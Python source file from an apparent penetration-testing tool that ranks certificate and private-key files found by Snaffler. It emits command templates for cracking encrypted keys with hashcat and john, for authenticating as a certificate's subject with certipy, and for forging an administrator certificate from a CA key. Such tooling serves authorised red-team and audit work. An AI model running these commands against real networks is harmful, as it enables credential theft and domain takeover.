"""Built-in analyzers: detector-specific logic that refines a hit from the finding.

A detector names one with ``analyzer = "..."``.
"""

from __future__ import annotations

from collections.abc import Callable
from dataclasses import dataclass

from snafflemap.analysis.keys import KeyInfo, inspect_key
from snafflemap.analysis.text import content_text, x509_reasons
from snafflemap.analysis.x509 import CertInfo, parse_reasons
from snafflemap.models import FileResult, Finding

#: Added to a certificate whose private key belongs to a CA (it can sign
#: certificates for any principal) or can authenticate a principal.
CA_KEY_BONUS = 10
CLIENT_AUTH_BONUS = 6


@dataclass(frozen=True, kw_only=True)
class Refinement:
    """How an analyzer adjusts a hit. ``None`` keeps the detector's value.

    *action* replaces the detector's action template; *secret* fills its
    ``{secret}`` placeholder.
    """

    crackable: bool | None = None
    usable: bool | None = None
    weight_bonus: int = 0
    weight_reason: str | None = None
    notes: tuple[str, ...] = ()
    action: str | None = None
    secret: str | None = None


NO_REFINEMENT = Refinement()

_INSPECT_CERT = (
    "openssl storeutl -noout -text {file}"
    "  # Snaffler reported no x509 details: check for a private key yourself"
)
_INSPECT_PEM = (
    "openssl storeutl -noout -text {file}"
    "  # Snaffler could not parse this PEM: look for a PKCS#8, EC or encrypted key"
)
_CRACK_PFX = (
    "pkcs12_to_hashcat.py {file} > pfx.hash"
    " && hashcat -m 24430 pfx.hash wordlist.txt"
    "  # PKCS#12 with a SHA-256 MAC: -m 24440"
)
_USE_PFX = "openssl pkcs12 -info -nokeys -in {file} -passin pass:{secret}"
_USE_PEM = "openssl x509 -in {file} -noout -subject -issuer -ext extendedKeyUsage"
# The password is attached with "=" so that certipy's argparse does not take
# one starting with "-" for an option.
_AUTH_PFX = (
    'certipy auth -pfx {file} -password={secret} -dc-ip "$DC_IP"'
    "  # client-auth (or no EKU, any purpose): authenticate as the subject (PKINIT)"
)
# Snaffler reads a PEM certificate and its RSA key from one file
# (FileClassifier.cs:263-275); certipy wants PKCS#12.
_PEM_TO_PFX = "openssl pkcs12 -export -in {file} -out cert.pfx -passout pass: && "
_AUTH_PEM = (
    _PEM_TO_PFX + 'certipy auth -pfx cert.pfx -dc-ip "$DC_IP"'
    "  # client-auth (or no EKU, any purpose): authenticate as the subject (PKINIT)"
)
#: hashcat 8.1 ``-hh``: 37800 PuTTY PPK v2, 37801 PPK v3 (Argon2); the
#: converter ships with hashcat.
_CRACK_PPK = (
    "ppk2hashcat.py {file} > ppk.hash && hashcat -m 37800 ppk.hash wordlist.txt"
    "  # PPK v3 (Argon2): -m 37801"
)
_USE_PPK = "puttygen {file} -O private-openssh -o openssh.key  # unencrypted PuTTY key"
# A key found in content may sit inside another file (a script, a YAML file):
# cut the PEM block out, without indentation.
_EXTRACT_PEM = (
    "sed -n '/-----BEGIN .*PRIVATE KEY/,/-----END .*PRIVATE KEY/s/^[[:space:]]*//p'"
    " {file} > key.pem && chmod 600 key.pem && "
)
#: hashcat 8.1 ``-hh``: 36800 OpenSSH bcrypt-pbkdf keys. ssh2john prefixes the
#: file name, hence ``--username``.
_CRACK_OPENSSH = (
    _EXTRACT_PEM
    + "ssh2john key.pem > key.hash && hashcat -m 36800 --username key.hash wordlist.txt"
)
#: Legacy PEM keys (``Proc-Type: 4,ENCRYPTED``): the ``DEK-Info`` cipher decides
#: the ``$sshng$N$`` type ssh2john writes (john/run/ssh2john.py:188-203) and so
#: the hashcat 8.1 mode: $0$ 3DES 22911, $6$ DES 22921, $1$/$3$ AES-128 22931,
#: $4$ AES-192 22941, $5$ AES-256 22951. ssh2john writes an AES-192 EC key as
#: $0$ (3DES), which no mode cracks, so it has no entry.
_LEGACY_PEM_MODES: dict[tuple[str, str], int] = {
    **{(kind, "DES-EDE3-CBC"): 22911 for kind in ("RSA", "DSA", "EC")},
    **{(kind, "DES-CBC"): 22921 for kind in ("RSA", "DSA", "EC")},
    **{(kind, "AES-128-CBC"): 22931 for kind in ("RSA", "DSA", "EC")},
    **{(kind, "AES-192-CBC"): 22941 for kind in ("RSA", "DSA")},
    **{(kind, "AES-256-CBC"): 22951 for kind in ("RSA", "DSA", "EC")},
}
_CRACK_SSH_JOHN = (
    _EXTRACT_PEM
    + "ssh2john key.pem > key.hash && john --wordlist=wordlist.txt key.hash"
    "  # cipher not visible or not supported by hashcat: john reads any $sshng$ type"
)
_CRACK_PKCS8 = (
    _EXTRACT_PEM
    + "pem2john.py key.pem > key.hash && john --wordlist=wordlist.txt key.hash"
    "  # encrypted PKCS#8 key"
)
_USE_KEY = (
    _EXTRACT_PEM + "ssh-keygen -y -f key.pem"
    "  # unencrypted: prints the public key; find where it is authorized"
)
#: hashcat 8.1 ``-hh``: 17010/17020/17030 GPG AES by S2K hash (SHA-1, SHA-512,
#: SHA-256), 17040 CAST5, 17050 AES-OCB.
_PGP_KEY = (
    _EXTRACT_PEM + "gpg --list-packets key.pem"
    "  # shows whether the secret key is protected; if so: gpg2john key.pem > gpg.hash"
    " && john --wordlist=wordlist.txt gpg.hash (hashcat -m 17010/17020/17030 by S2K"
    " hash, -m 17040 CAST5, -m 17050 AES-OCB)"
)
_FORGE = (
    'certipy forge -ca-pfx {file} -upn "administrator@$DOMAIN"'
    "  # CA key: forge a certificate for any principal (remove a PFX password first)"
)
_FORGE_PEM = (
    _PEM_TO_PFX + 'certipy forge -ca-pfx cert.pfx -upn "administrator@$DOMAIN"'
    "  # CA key: forge a certificate for any principal"
)


def _is_pem(finding: FileResult) -> bool:
    # Deliberately case-insensitive, unlike Snaffler's parseCert
    # (FileClassifier.cs:263), which sends a ".PEM" file to the PKCS#12 loader:
    # either way HasPassword on a PEM-named file only means Snaffler could not
    # parse it, and openssl reads the file as PEM.
    return finding.name.casefold().endswith(".pem")


def _cert_notes(info: CertInfo) -> list[str]:
    notes = []
    if info.subject:
        notes.append(f"subject: {info.subject}")
    if info.ekus:
        notes.append(f"EKU: {' | '.join(info.ekus)}")
    elif info.has_private_key and not info.is_ca:
        notes.append("no EKU extension: any purpose, client authentication included")
    if info.is_ca:
        notes.append("CA certificate (Basic Constraints)")
    if info.issuer:
        notes.append(f"issuer: {info.issuer}")
    if info.expiry:
        notes.append(f"expires: {info.expiry}")
    if info.unparsed:
        notes.append(f"unrecognised x509 details: {info.unparsed}")
    return notes


def _x509(finding: Finding) -> Refinement:
    """Refine a certificate hit from Snaffler's x509 check results."""
    if not isinstance(finding, FileResult):
        return NO_REFINEMENT
    reasons = x509_reasons(finding)
    if reasons is None:
        return Refinement(
            notes=("not x509-checked by Snaffler (no CheckForKeys result)",),
            action=_INSPECT_CERT,
        )
    info = parse_reasons(reasons)
    pem = _is_pem(finding)
    if info.empty:
        notes = [
            "Snaffler reported no x509 details: a certificate without a private "
            "key, or a file it could not parse (key-only, PKCS#8 or EC PEM, "
            "or a read error)"
        ]
        if finding.alt_path:
            notes.append(
                "SCCM ContentLib file: Snaffler x509-checks the DataLib name, "
                "which is not the file, so it never reports details for these"
            )
        return Refinement(
            notes=tuple(notes), action=_INSPECT_PEM if pem else _INSPECT_CERT
        )
    if info.has_password:
        if pem:
            return Refinement(
                notes=(
                    "HasPassword is unreliable for PEM files: Snaffler reads "
                    "PEM without a password, so it only means parsing failed",
                ),
                action=_INSPECT_PEM,
            )
        return Refinement(
            crackable=True,
            notes=("password protected; Snaffler's password guesses failed",),
            action=_CRACK_PFX,
        )

    notes = _cert_notes(info)
    secret = info.cracked_passwords[0] if info.cracked_passwords else ""
    if info.no_password_required:
        notes.insert(0, "opens without a password")
    elif info.password_blank:
        notes.insert(0, "password is blank")
    elif info.cracked_passwords:
        notes.insert(0, "password cracked by Snaffler")
    if not info.has_private_key:
        notes.append("no private key reported")
        return Refinement(
            notes=tuple(notes), action=_USE_PEM if pem else _USE_PFX, secret=secret
        )

    notes.insert(0, "has a private key")
    if info.is_ca:
        bonus, reason = CA_KEY_BONUS, "ca-key"
        action = _FORGE_PEM if pem else _FORGE
    elif info.client_auth:
        bonus, reason = CLIENT_AUTH_BONUS, "client-auth"
        action = _AUTH_PEM if pem else _AUTH_PFX
    else:
        bonus, reason, action = 0, None, _USE_PEM if pem else _USE_PFX
    return Refinement(
        usable=info.opened,
        crackable=False,
        weight_bonus=bonus,
        weight_reason=reason,
        notes=tuple(notes),
        action=action,
        secret=secret,
    )


def _crack_key(info: KeyInfo) -> str:
    if info.kind.startswith("PuTTY"):
        return _CRACK_PPK
    if info.kind == "PKCS#8":
        return _CRACK_PKCS8
    if info.kind == "OpenSSH":
        return _CRACK_OPENSSH
    mode = _LEGACY_PEM_MODES.get((info.kind, info.cipher or ""))
    if mode is None:
        return _CRACK_SSH_JOHN
    return (
        _EXTRACT_PEM + "ssh2john key.pem > key.hash"
        f" && hashcat -m {mode} --username key.hash wordlist.txt"
        f"  # legacy PEM key, {info.cipher}"
    )


def _private_key(finding: Finding) -> Refinement:
    """Refine a private-key hit from the key header in the decoded content: an
    encrypted key is crackable, an unencrypted one usable.
    """
    if not isinstance(finding, FileResult):
        return NO_REFINEMENT
    content = content_text(finding)
    info = inspect_key(content) if content is not None else None
    if info is None:
        return NO_REFINEMENT
    if info.kind == "PGP":
        return Refinement(notes=(info.description,), action=_PGP_KEY)
    if info.encrypted is None:
        return Refinement(notes=(info.description,))
    if info.encrypted:
        action = _crack_key(info)
    else:
        action = _USE_PPK if info.kind.startswith("PuTTY") else _USE_KEY
    return Refinement(
        crackable=info.encrypted,
        usable=not info.encrypted,
        notes=(info.description,),
        action=action,
    )


ANALYZERS: dict[str, Callable[[Finding], Refinement]] = {
    "x509": _x509,
    "private-key": _private_key,
}
